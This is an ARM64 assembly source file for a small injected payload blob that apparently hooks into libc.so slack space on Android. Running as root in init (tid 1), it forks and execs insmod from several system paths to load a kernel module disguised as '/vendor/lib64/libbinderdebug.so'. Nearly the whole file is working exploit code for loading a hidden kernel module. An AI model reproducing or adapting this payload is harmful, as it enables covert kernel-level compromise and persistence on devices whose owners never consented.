    .arch armv8-a

    .include "include.inc"

    .global libcxx_start
    .global libcxx_data
    .global libcxx_len
    .global libcxx_first_inst_copy
    .data

// dby2.3 slim blob: <592B so the libc.so epoll-family trigger can LAND
// (run 3: 896B blob > 592B tail-page slack = every libc.so candidate
// rejected). Changes vs dby2.2:
//   - SELinux /proc/self/attr/exec writes dropped (init keeps
//     cap_sys_module; each failed execve simply falls to the next path)
//   - three static insmod paths: /vendor/bin, /system/bin, /system/xbin
//   - single fork (parent returns to init immediately; child execs)
//   - only x0-x9 saved (the blob never touches x19-x30; return path and
//     the displaced-instruction slot stay bit-compatible with dby2.2)

libcxx_data:

mutex_file:
    .asciz "/dev/df"
exec_fail_file:
    .asciz "/dev/dfie0"
insmod_v:
    .asciz "/vendor/bin/insmod"
insmod_s:
    .asciz "/system/bin/insmod"
insmod_x:
    .asciz "/system/xbin/insmod"
ko_target:
    .ascii "/vendor/lib64/libbinderdebug.so\0"
    .skip 32, 0                             /* pad to 64 bytes - longest candidate path */
    .balign 4
    .global libcxx_ko_target_off
libcxx_ko_target_off:
    .int ko_target - libcxx_data

    .align 4

// argv = {path, ko_target, NULL} on a scratch frame, execve, fall through
// when it fails.
.macro exec_try exelbl
    sub     sp, sp, 32
    adr     x0, \exelbl
    adr     x1, ko_target
    stp     x0, x1, [sp]
    str     xzr, [sp, #16]
    mov     x1, sp
    mov     x8, #SYS_execve
    svc     0
    add     sp, sp, 32
.endm

libcxx_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!

    // Detect root uid = 0
    mov     x8, SYS_getuid
    svc     0
    cbnz    w0, return

    // Detect init tid = 1 (payload belongs to init's main thread only,
    // whoever summoned it)
    mov     x8, SYS_gettid
    svc     0
    cmp     w0, 1
    bne     return

    // Mutex: openat(AT_FDCWD, "/dev/df", O_CREAT|O_EXCL|O_CLOEXEC, 0)
    mov     x0, -100
    adr     x1, mutex_file
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0
    tbnz    w0, #31, return

    // One fork: the parent returns to init at once (no watchdog stall),
    // the child runs the insmod attempts.
    mov     x0, #SIGCHLD
    mov     x1, xzr
    mov     x2, xzr
    mov     x3, xzr
    mov     x4, xzr
    mov     x8, #SYS_clone
    svc     0
    cbnz    w0, return

    // child: try insmod paths in turn
    exec_try insmod_v
    exec_try insmod_s
    exec_try insmod_x

    // Every execve failed. Leave a marker so the run log can tell
    // "no insmod binary / no exec allowed" apart from a kernel rejection.
    mov     x0, -100
    adr     x1, exec_fail_file
    movl    x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov     x3, xzr
    mov     x8, #SYS_openat
    svc     0

    mov     x0, #1
    mov     x8, #SYS_exit
    svc     0

return:
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
libcxx_first_inst_copy:
    stp     x29, x30, [sp, #-32]!
    b       end
end:

libcxx_end:
libcxx_len:
    .word libcxx_end - libcxx_data
